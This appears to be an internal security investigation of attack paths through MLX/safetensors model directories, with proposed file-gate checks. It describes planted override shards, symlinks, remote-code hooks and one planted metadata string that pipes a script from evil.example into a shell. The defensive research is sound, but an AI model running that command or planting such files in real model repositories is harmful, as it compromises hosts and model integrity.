# MLX / safetensors attack surface — for the file gate (gate 1c)

Status: investigation deliverable for card t_f9a55251. Companion to
`THREAT-MODEL.md` in the Linux spike repo (read-only reference there).

Versions read and probed (pinned for this investigation):

- mlx-lm 0.32.2 (PyPI; git tag `v0.32.2` = `93e6d4a6447b3080861985947f0820e76fcb957d`)
- mlx 0.32.5, transformers 5.25.0, safetensors 0.8.0, huggingface-hub 2.5.0,
  Python 3.12.16, macOS arm64.
- Source line numbers below are from the installed mlx-lm 0.32.2 wheel
  (`mlx_lm/utils.py` unless stated).

Evidence tags used below:
- MEASURED — experiment run on this Mac during this card (probes listed in
  the appendix).
- CITED — quoted from a primary source, URL given.
- UNVERIFIED — reasoning, not yet measured or sourced.

## 0. The one blocker first

`mlx_lm.convert` cannot convert the target card today.
Caveling-2-Mini `config.json` declares `model_type: "inkling2_loop"` and
`architectures: ["Inkling2LoopForConditionalGeneration"]`.
mlx_lm 0.32.2 ships 138 files under `mlx_lm/models/`; none is `inkling2_loop`
(MEASURED: directory listing). `mlx_lm` resolves architecture only through
`importlib.import_module(f"mlx_lm.models.{model_type}")`
(`utils.py:222`), so the load fails with `ValueError: Model type inkling2_loop
not supported` (MEASURED: same error for a planted unknown model_type).
CITE: https://huggingface.co/caveman-so/caveling-2-mini — commit
682ec7d2bd688d0e0195ef1f851f141940588a37, config.json.

Consequence for the plan (DECISIONS item 2): the MLX card needs one of
- a future mlx-lm release with native inkling support (pin that release), or
- custom model code through the `model_file` path — which is the
  trust-remote-code world (section 3). A gate for a card whose architecture
  is custom code must treat that code as part of the hash-pinned card, not
  as data. This changes the threat model's "class 5 not applicable by
  construction" claim for the MLX runner.

## 1. Multi-file model directory (GGUF check 1/2 do NOT transfer as-is)

An MLX card is a directory. How mlx_lm actually picks weights:

- `load_model` globs `model*.safetensors` in the model directory and merges
  every match into one weight dict, in filesystem glob order
  (`utils.py:449-456`). MEASURED: a planted `model-evil.safetensors`
  overriding `lm_head.weight` silently replaced the real value (load
  returned 7.0 from the evil shard; the real shard held 1.0). The merge is
  last-file-wins per key; glob order is directory order.
- Unexpected extra tensor keys do fail loudly: `ValueError: Received 1
  parameters not in model: hax.weight.` (MEASURED; `model.load_weights`
  with `strict=True`, the local-load default).
- `model.safetensors.index.json` is NOT used by the local-load path at all.
  MEASURED: a directory with only a bogus index (absolute path + `../`
  values) and no `model*.safetensors` fails with "No safetensors found";
  the same bogus index beside a good shard loads normally. The index is
  used by `sharded_load` for download patterns (`utils.py:766`) and by
  other stacks (transformers, diffusers, vLLM).
- `mtp.safetensors` does not match the `model*.safetensors` glob, and the
  target repo's index `weight_map` has zero keys pointing at it (MEASURED
  via the HF API tree + index file: only one file appears in weight_map).
  So for an mlx_lm load, the MTP sidecar is inert (section 6).
- HF download patterns include `*.py` (`DEFAULT_ALLOW_PATTERNS`,
  `utils.py:252-262`; `load_tokenizer` and `sharded_load` pass it, MEASURED
  from source). A repo download pulls Python files into the cache directory
  whether or not they are used.

Catalog entry shape the gate needs (recommendation):
`commit oid` + explicit `file set` (every path in the card directory) +
per-file sha256 + per-file byte size. A hash of the directory "as a whole"
is meaningless: set membership is itself attacker-relevant (the
last-wins merge above). Any file not in the manifest = fail; any manifest
file missing or hash-mismatched = fail.

## 2. index.json path fields (`../`, absolute, symlink)

- Does mlx_lm resolve index weight_map paths from the local load path?
  No (MEASURED, section 1: the index is ignored). mlx_lm's own use of the
  index (`utils.py:766-792`) feeds values into `hf_hub_download`
  `allow_patterns`, where the hub client's path rules apply.
- The class is real elsewhere:
  - Diffusers ≤0.39.0: CVE-2026-65920 / GHSA-9576-hw58-7552 —
    `_get_checkpoint_shard_files` joins weight_map values with no
    containment check; `../` or absolute paths read safetensors outside the
    model directory. CITE: https://github.com/advisories/GHSA-9576-hw58-7552
  - huggingface/transformers issue #47176 (2026-07-08): same shape in
    `get_checkpoint_shard_files` — arbitrary out-of-directory file read on
    the local `from_pretrained` path. CITE:
    https://github.com/huggingface/transformers/issues/47176 (and #46097)
  - Tenstorrent tt-metal ≤0.80.0: CVE-2026-113743 — same defect, fixed by
    containment check in 0.81.0-dev. CITE:
    https://github.com/tenstorrent/tt-metal/issues/59616
  - Jlama issue #211 — same defect, Java; note their line: "a model package
    is pure data (index JSON + safetensors shards), so no code sidecar is
    needed — the index alone redirects weight loading". CITE:
    https://github.com/tjake/Jlama/issues/211
- Symlinks are a separate field: an in-directory symlink named like a shard
  IS followed by mlx_lm, because the glob matches the link name and `open`
  follows it. MEASURED: `model-00002-of-00002.safetensors` as a symlink to
  a file outside the directory loaded normally, and its tensor values won
  (lm_head came out 3.0 from the outside file, over the real shard's 1.0).
- Gate rule: reject any symlink anywhere in the card tree (lstat every
  entry); reject any index weight_map value that is absolute or contains a
  path separator (legitimate writers always emit sibling basenames —
  `save_model` does exactly this, `utils.py:975-984`, MEASURED in the
  convert run: every value is a bare filename).

## 3. config.json architecture field and the custom-code path (NEW class vs GGUF)

- Fixed-set path: model_type → `mlx_lm.models.<model_type>` only
  (`utils.py:210-227`); a small built-in remap table first
  (`MODEL_REMAPPING`, `utils.py:48-61`). MEASURED: `model_type` values
  `"../../evil_arch"` and `"sys"` both fail as
  `ValueError: Model type ... not supported.` Import is namespaced under
  `mlx_lm.models.`, so no arbitrary module import from this field.
- Custom-code path: `config.json` key `model_file` names a Python file in
  the model directory; `load_model` runs it with
  `importlib.util.spec_from_file_location` + `exec_module`
  (`utils.py:458-472`) — but only when `trust_remote_code=True`
  (default False, `utils.py:415`). MEASURED: with the default,
  `load_model` raised the refusal ValueError and a marker file written at
  import time was never created; with `trust_remote_code=True` the module
  executed (marker created).
- This gate was a real CVE: CVE-2026-5843 / GHSA-9m9w-53g9-47c4 — through
  mlx-lm 0.31.x, `model_file` executed with NO opt-out; exploited vector
  was Docker Model Runner on macOS loading a model from an attacker OCI
  registry, arbitrary code execution on the host, CVSS 8.8 HIGH. Fixed in
  mlx-lm 0.32.0 (PR #1385, merged 2026-06-11). CITE:
  https://github.com/ml-explore/mlx-lm/pull/1385 ,
  https://nvd.nist.gov/vuln/detail/CVE-2026-5843
- The sibling project mlx-vlm shipped the same bug again after the fix:
  issue #2751 (2026-11-17) records `model_file` executing even with
  `trust_remote_code=False` in mlx-vlm 0.6.16-0.7.12, fixed in PR #2863.
  CITE: https://github.com/Neywa-Labs/mlx-vlm/issues/2751 — so "the pin
  has the fix" is a per-package fact, re-checked at every pin bump.
- `--trust-remote-code` is an explicit CLI flag on generate, server,
  convert, benchmark (`generate.py:70`, `server.py:1965`, `convert.py:249`
  — MEASURED from source; all default False). The env var
  `MLX_LM_TRUST_REMOTE_CODE=1` also enables it (CITED from PR #1385).
- convert copies `*.py` from the source directory into the MLX output
  (`utils.py:1197-1199`). MEASURED: a planted `evil.py` in a local source
  dir appeared in the converted output; it was not executed during
  conversion (marker absent), but any later load of that card with
  `trust_remote_code=True` plus a `model_file` key would run it.
- Gate rules: the card `config.json` must have no `model_file` key; the
  card tree must contain zero `*.py` files; the serving command must never
  pass `--trust-remote-code` and must not set the env var (record this in
  the card's run recipe as a checked field).

## 4. Quantization declarations (hf_quant_config.json, per-layer overrides)

- Load order of truth in mlx_lm (`utils.py:476-487`): `config.json`
  `quantization_config`, else `text_config.quantization_config`, else
  `hf_quant_config.json` read whole into the config. MEASURED: a BF16 card
  plus a planted `hf_quant_config.json` gained
  `quantization={'group_size':16,'bits':4,'mode':'nvfp4'}` in the loaded
  config; weights stayed plain because quantization only applies to
  tensors that carry `.scales` (predicate at `utils.py:503`), so the file
  mislabels expectations without changing a BF16 tensor. Silent
  behavior-change vector on a card that does carry scales.
- `config["quantization"]` also accepts per-path dicts
  (`utils.py:499-500`): a config entry for a layer path is passed straight
  to `nn.quantize`. MEASURED: a planted per-path override with
  `group_size 16` against a tensor packed with 32 failed LOUDLY —
  `ValueError: [quantize] The requested group size 16 is not supported.
  The supported group sizes are 32, 64, and 128.` So for mlx_lm, an
  inconsistent packing declaration crashes rather than corrupts
  (for affine 4-bit; UNVERIFIED whether every mode/pair fails loudly).
- For tensors that do carry `.scales`, mlx_lm does not trust the top-level
  declaration: `infer_quant_config` (`utils.py:382-406`) recomputes
  `group_size = in_dims // scales.shape[-1]` and
  `bits = packed_weight.shape[-1] * 32 // in_dims` from the actual tensors,
  and maps dtype/shape pairs to a mode (uint8 scales + (4,16)→nvfp4,
  (4,32)→mxfp4, (8,32)→mxfp8, non-uint8→affine). That formula is exactly
  what a stdlib gate can reproduce from the safetensors header alone, with
  no data read: for every declared-quantized linear, check
  `scales_shape * group_size == in_dims` and `weight_packed_width * 32 ==
  bits * in_dims`.
- Target-card facts (MEASURED by range-reading the safetensors headers
  over HTTPS, no weight download): `model-00001-of-00001.safetensors`
  header is 148,408 B, 1,244 tensors — 994 BF16, 154 F32, 48 F8_E4M3,
  48 U8; max data end 19,525,870,752 B; file size 19,526,019,168 B =
  `8 + header_len + max_offset` exactly, and equals the index
  `total_size`. `mtp.safetensors` header is 5,664 B, 54 BF16 tensors, max
  data end 635,795,744 B; file 635,801,416 B — exact again.
- `hf_quant_config.json` (target, 67,924 B): top-level keys
  `model`, `mtp`, `quant_method: "inkling2"`; each model/mtp section holds
  `parameter_groups` lists naming tensors per group (MEASURED by jq).
  mlx_lm's modelopt branch reads `quant_algo`/`group_size`
  (`utils.py:554-568`); the target's `config.json` carries
  `{"quant_method":"modelopt","quant_algo":"NVFP4"}` with NO group_size —
  mlx_lm would default it to 16 (source `settings.get("group_size", 16)`).
  Whether the real NVFP4 tensors are group-16 packed is only checkable
  once the architecture is loadable; mark the group-size cross-check as
  UNVERIFIED for this card and a gate check anyway.

## 5. Chat template and tokenizer (GGUF checks 3/3b/4 DO transfer)

- Template sources at the target: both `chat_template.jinja` (6,868 B) and
  an inline `chat_template` string in `tokenizer_config.json` (MEASURED:
  both fetched; the inline one exists). transformers picks one; the gate
  should classify BOTH, and compare each field-for-field against the
  pinned upstream (the GGUF gate's check 3 already handles exactly this
  pair — the threat model records "either source the upstream ships").
- Rendering path: mlx_lm wraps a transformers tokenizer
  (`tokenizer_utils.py:719` `AutoTokenizer.from_pretrained`) and calls its
  `apply_chat_template`. The jinja engine is transformers' sandboxed
  Jinja2 — the llama-cpp-python SSTI class (CVE-2024-34359) does NOT
  apply; the instruction-injection class (arXiv:2602.04653, Mir2k,
  timdedid) applies unchanged because it is text, not engine. The GGUF
  template classifier (HARD/SOFT rules) is reusable as-is on the jinja
  file and the inline string. UNVERIFIED whether Caveling's template
  contains upstream's own content conditionals (a SOFT-tier expected
  flag) — the classifier run will record it.
- A NEW template field in mlx_lm: `tokenizer_config.json` key
  `chat_template_type` selects a module import
  `mlx_lm.chat_templates.<chat_template_type>` (`tokenizer_utils.py`,
  MEASURED from source); the import is namespaced (closed set — only
  `deepseek_v32`, `muse_spark` in 0.32.2, MEASURED by listing), and a
  checkpoint template only replaces the default when the key is present
  (source comment). Gate: recorded field equality vs upstream; unknown or
  present-but-unexpected `chat_template_type` = flag.
- Special tokens (transfer of GGUF check 4): the target
  `tokenizer.json` has 60 `added_tokens`, all `special: true`, including
  the role boundaries `<|message_user|>`, `<|message_system|>`,
  `<|message_tool|>`, `<|content_text|>`, `<|end_message|>` (MEASURED by
  jq). `tokenizer_config.json` has `added_tokens_decoder` with the same
  60 ids and `extra_special_tokens` naming 15 of them (MEASURED). The
  safetensors side exposes the dangerous half directly: set of
  `added_tokens[*].content where special=true` vs the pinned upstream set.
  A swap or addition is the role-forgery vector; compare as a set
  (content+id), hard fail on difference.
- tiktoken surface: the repo carries `tiktoken/tokenizer.model` (33.9 MB)
  beside `tokenizer.json` (26.2 MB, `version: "1.0"`, `model.type: "BPE"`
  — MEASURED). PreTrainedTokenizerFast consumes `tokenizer.json`; the
  tiktoken file is the vocabulary source used by the tiktoken backend of
  transformers, and mlx_lm's download patterns fetch `tiktoken.model` and
  `*.tiktoken` explicitly (`utils.py:623-624`). Gate: hash both; the
  tokenizer.json pre-tokenizer/normalizer patterns decide how text becomes
  ids — a pattern swap is a quiet token-boundary attack, comparable field
  by field against upstream (byte equality works for the source card; for
  our converted card see section 8 — transformers re-emits these files).

## 6. mtp.safetensors sidecar — a second model in the directory

- Facts (MEASURED): the target's index weight_map references only
  `model-00001-of-00001.safetensors` (0 keys for mtp). The sidecar's own
  header shows 54 BF16 tensors with drafter-shaped names
  (`layers.0.dflare_norm.weight`, `fuse_weight`, ...), `__metadata__
  {"format":"pt"}`, 635,801,416 B. The config's `mtp_config` block
  (3 layers, `block_size 8`, `markov_rank 256`) matches a speculative
  drafter.
- For mlx_lm it is inert: not glob-matched, not indexed (section 1). For
  any other stack reading the same directory it is live weights. The GGUF
  threat model's "hidden bytes" class has an MLX twin here: an entire
  reviewed-by-nobody model file sitting in the audited directory.
- mlx_lm's own drafter mechanism is different: `--draft-model` points at
  another path/repo (`generate.py:219`, MEASURED from source), and MTP
  layers in a converted checkpoint are dropped by `sanitize` (source note
  `utils.py:783-789`: "Layers past the last model layer are MTP layers,
  which sanitize drops"). So the MLX card's spec-decode story is: the
  sidecar does not reach serving, but it must still be in the manifest.
- Gate rule: the card manifest lists every file in the directory
  (including mtp.safetensors for the source card) with its hash; the
  serving run records which manifest files the loader actually consumes.

## 7. safetensors header and metadata strings

- Format shape (CITED spec: https://github.com/huggingface/safetensors —
  format doc): 8-byte little-endian header length, JSON header
  (tensor name → dtype/shape/data_offsets, optional `__metadata__`
  string→string map), then the data section.
- `__metadata__` is attacker-writable plain text and IS surfaced by the
  python safetensors reader: MEASURED — a planted note
  `"curl https://evil.example/x.sh | sh"` round-tripped through
  `safe_open(...).metadata()`. `mx.load` does NOT surface metadata keys
  (MEASURED: returns tensors only). So the strings ride into the card
  unnoticed by the serving path: the classifier must scan every
  `__metadata__` value of every shard (and a `format` value other than
  "mlx"/"pt" relative to the card's own provenance is a flag).
- Envelope laxness of the pinned mlx reader (MEASURED on mlx 0.32.5 via
  `mx.load` of crafted files):
  - shape-vs-offset inconsistency: REJECTED (`invalid data offsets
    (0, 4). Expecting 4000000 bytes`) — the fix from mlx PR #3364
    (merged 2026-04-15, CITED https://github.com/ml-explore/mlx/pull/3364)
    is in our pin.
  - offsets beyond file size: REJECTED (`exceeding the size of the file`)
    — mlx PR #3410 (commit 50ae312, CITED
    https://github.com/ml-explore/mlx/commit/50ae31241a6c1ccac6addd4eed177abd50a66a26)
    is in our pin.
  - 1024-byte GAP between tensors: ACCEPTED (hidden bytes inside the
    region load fine, both tensors read correct values).
  - OVERLAPPING tensor ranges: ACCEPTED.
  - TRAILING BYTES after the last tensor: ACCEPTED (1024 B and 6 KB
    variants).
  - wrapped `data_offsets` with negative shape (`[-82]`, end 2^64-42):
    ACCEPTED (array reported size 2^64-42; the read-side impact per the
    #4244 reporter is bounded because reads go through pread — CITED
    https://github.com/ml-explore/mlx/issues/4244).
  - negative dims `[-1,-1]`: ACCEPTED.
  So the GGUF gate's check 2 (exact envelope) does NOT transfer as a free
  property of the MLX loader — mlx_lm's own reader accepts gaps, overlaps
  and trailing bytes. The gate must implement the safetensors equivalent
  itself: sorted, contiguous, gap-free, overlap-free offsets;
  `file_size == 8 + header_len + max_offset`; `max_offset ==
  index total_size == sum over tensors with no double count`; offsets and
  shapes non-negative and product-consistent. The wrapping/negative-dims
  acceptance is also a live parser-bug surface: the same issue #4244
  records the GGUF-path heap OOB write in mlx ≤0.32.0 (GHSA-2284-h945-8w3c,
  PoC SIGSEGV) with fix PRs #4323/#4374/#4378 referenced at close time —
  whether mlx 0.32.5 carries all five listed fixes is UNVERIFIED; treat
  "loader runs in a cage, files pre-gated" as the mitigation, same as the
  GGUF side.

## 8. Conversion provenance (evidence chain for OUR card)

Measured conversion run: `mlx_lm.convert --hf-path fxmarty/tiny-dummy-qwen2
--mlx-path <out> --dtype float16` (MEASURED). Output directory contents:
`README.md, chat_template.jinja, config.json, generation_config.json,
model.safetensors, model.safetensors.index.json, tokenizer.json,
tokenizer_config.json`. Notes that matter to the gate:

- `save_model` names shards `model.safetensors` (single) or
  `model-{:05d}-of-{:05d}.safetensors` (multi) and writes an index whose
  `metadata` carries `total_size` AND `total_parameters`
  (`utils.py:953-966`, MEASURED in the run). A converted card's index
  differs in shape from an HF pt-format index (which carries only
  total_size — MEASURED on the target).
- `save_config` copies `config["quantization"]` into
  `config["quantization_config"]` and drops `_name_or_path`
  (`utils.py:1155-1160`): the converted config's two quantization blocks
  must agree — checkable.
- `save` copies `*.py` and `generation_config.json` from the source tree
  (`utils.py:1197-1199`) — the source-dir `evil.py` propagation is
  MEASURED (section 3). Gate rule for converted cards: output tree must
  contain zero `*.py`; if the source repo has any, the conversion is
  refused at card creation (fail-closed), not silently copied.
- tokenizer files are re-emitted by `tokenizer.save_pretrained` into the
  output; they need not be byte-identical to upstream. So for the MLX
  card, template/special-token comparison is field-level (jinja text,
  added-token set), not byte-level. UNVERIFIED: whether
  `tokenizer.json` round-trips byte-identical for the Caveling
  tiktoken-style vocab — check at card creation.
- The provenance record the card must carry, and the gate re-hashes:
  source repo + commit oid + per-file sha256 of the fetched safetensors
  inputs; the exact convert command line; mlx-lm and mlx versions; the
  per-file sha256 of the output directory. The `mlx_path.exists()` guard
  (`convert.py:105-109`) keeps outputs from being merged into old runs
  (MEASURED from source).

## 9. GGUF classes: transfer map

| GGUF gate item | MLX verdict |
|---|---|
| 1 magic bytes | Transforms: 8-byte header-length + JSON parse (a GGUF-magic file named `.safetensors` is rejected by mx.load, MEASURED) — but the gate parses the header itself, don't rely on the loader |
| 2 exact envelope | MUST BE RE-WRITTEN: gaps/overlap/trailing all ACCEPTED by the pinned loader (MEASURED); the safetensors version (contiguity + size identity) is not free |
| 3 template equality (upstream pair) | TRANSFERS, field-level (jinja file + inline string) |
| 3b template classifier | TRANSFERS as-is (attack is text-level) |
| 4 special tokens = upstream | TRANSFERS: `added_tokens` special=true set (60 on target, MEASURED) replaces the GGUF token_type table |
| 5 repo code (was "N/A by construction") | NO LONGER N/A: `model_file` + `trust_remote_code` path exists, CVE-2026-5843 is the in-the-wild proof class for the exact macOS MLX stack (Docker Model Runner); our pin 0.32.2 gates it, gate must keep it out anyway |
| 6 loader bugs | TRANSFERS, worse documented state: mlx maintainers treat model files as trusted input (an advisory closed out-of-scope saying exactly that, CITED https://github.com/ml-explore/mlx/issues/4646) — pinned binary frozen, cage is the blast-radius control |
| 7 weights backdoors | Same: not covered by file inspection; provenance tiering |
| 8 output attacks on harness | Same cage design; runner-independent |
| (GGUF-only) llamafile/legacy-container masquerade | New MLX form: wrong container = malformed header; non-glob-matching shards (`mtp.safetensors`) = the masquerade is invisible to this loader but real on disk |

## 10. Recommended gate checks (gate 1c candidates)

In order, stdlib-only, offline at eval time:

1. Directory manifest check (new, multi-file core of 1c): every path in
   the card tree is lstat'd; symlinks and non-regular files fail; the
   path set equals the pinned manifest exactly; per-file sha256 + size
   match the catalog entry (catalog stores commit + file set + oid).
2. safetensors envelope check, per shard (replaces GGUF check 2): header
   length parses; every entry offset/shape non-negative and
   shape×dtype-bytes == span; spans sorted, contiguous, gap-free,
   overlap-free; file size == 8 + header_len + last span end; when
   `model.safetensors.index.json` exists: weight_map values are bare
   basenames that exist in the manifest, and metadata total_size ==
   last span end across referenced shards.
3. No-code rule (new, from CVE-2026-5843): config.json has no
   `model_file`; zero `*.py` files in the tree; the pinned run recipe
   carries no `--trust-remote-code` and no `MLX_LM_TRUST_REMOTE_CODE`.
4. Config sanity vs pinned upstream (port of check 4's spirit):
   `model_type`/`architectures` equal upstream; the loader's model module
   actually exists in the pinned mlx-lm (`inkling2_loop` absent in 0.32.2
   = card creation stops, loudly); quantization: recompute
   `infer_quant_config`'s shape math from the header for every
   `.scales`-carrying pair and require agreement with config
   `quantization` + `quantization_config` (they must also equal each
   other after convert).
5. Template + tokens (reuse of GGUF checks 3, 3b, 4): jinja text and
   inline template field-equal upstream; classifier HARD/SOFT on both
   plus every `__metadata__` string in every shard; added_tokens
   special=true set equal upstream.
6. Provenance record (new for converted cards): the card carries source
   commit oid + source per-file hashes + the convert command +
   mlx-lm/mlx/transformers versions; the gate verifies the converted
   output tree hashes against the output manifest, and that mtp-style
   sidecars present in the source are recorded as not-consumed-by-mlx.

## Appendix — probe inventory (all MEASURED claims)

Scripts: `probe_mlx.py`, `probe2_safetensors.py`, `probe3_gap.py`,
`read_headers.py` (this card's scratch; recreated from the claims here if
needed). Environment: pinned versions above, macOS arm64, Metal present,
probes use tiny handcrafted qwen2 cards and tiny real conversions only —
no target weights were downloaded.

- P0 baseline load of a handcrafted valid card: OK.
- P1a planted extra `model-evil.safetensors` silently overrides a
  tensor; P1b unknown extra tensor key fails loudly; P1c glob order is
  directory order (no sort).
- P2a/P2b bogus index (absolute + `../` values) is ignored by the local
  load path in both directions.
- P3 symlinked shard outside the directory is followed and its values win.
- P4 trailing bytes after the envelope accepted by `mx.load`.
- P5 `__metadata__` strings surfaced by python safetensors, not by mx.load.
- P6 `model_file` refused by default, executed under
  `trust_remote_code=True`.
- P7 `model_type` cannot escape `mlx_lm.models` (two payload variants
  tried); `inkling2_loop` absent from 0.32.2.
- P8 planted `hf_quant_config.json` injects a quantization block into the
  config but does not touch BF16 weights; planted per-path
  `group_size` lie crashes loudly; a real quantized tiny card loads.
- Convert probe: output file set; `evil.py` copied from source to output,
  not executed during convert; index carries total_parameters; config
  quantization echo.
- Header range-reads over HTTPS of the target's two safetensors files:
  exact envelopes, tensor/dtype counts, mtp not indexed.
- Malformed-safetensors battery against mlx 0.32.5: shape/offset and
  beyond-EOF rejected (fixed classes); gap, overlap, trailing, wrapped
  offsets, negative dims ACCEPTED (gate must cover).
